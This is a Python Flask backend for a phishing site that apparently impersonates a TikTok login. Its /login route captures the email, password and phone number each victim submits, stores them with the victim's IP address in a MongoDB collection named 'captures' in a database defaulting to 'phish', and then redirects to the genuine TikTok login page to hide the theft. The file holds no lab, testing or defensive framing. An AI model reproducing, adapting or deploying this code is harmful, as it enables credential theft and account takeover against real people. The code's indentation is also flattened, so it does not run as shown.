#!/usr/bin/env python3
import os, json
from datetime import datetime
from flask import Flask, request, render_template, redirect
import pymongo
from dotenv import load_dotenv

app = Flask(__name__, template_folder='templates')
load_dotenv() # loads .env into os.environ

# ---------- MongoDB ----------
MONGO_URI = os.getenv('MONGO_URI')
MONGO_DB = os.getenv('MONGO_DB', 'phish')
MONGO_COL = os.getenv('MONGO_COL', 'captures')

# Connect to MongoDB Atlas
client = pymongo.MongoClient(MONGO_URI)
db = client[MONGO_DB]
coll = db[MONGO_COL]

# ---------- Logging ----------
def log_to_mongo(row_id, payload):
coll.insert_one({
"row_id": row_id,
"ts": payload["ts"],
"ip": payload["ip"],
"email": payload["email"],
"password": payload["password"],
"phone": payload.get("phone")
})

# ---------- Routes ----------
@app.route('/')
def index():
return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
email = request.form.get('email', '')
password = request.form.get('pw', '')
phone = request.form.get('phone', '')

# Build a unique row identifier
row_id = datetime.now().strftime('%Y%m%d%H%M%S') + '_' + request.remote_addr

payload = {
"ts": datetime.now().isoformat(),
"ip": request.remote_addr,
"email": email,
"password": password,
"phone": phone
}

log_to_mongo(row_id, payload)

return redirect('https://www.tiktok.com/login')

# ---------- Run ----------
if __name__ == '__main__':
app.run(host='0.0.0.0', port=80, debug=False)
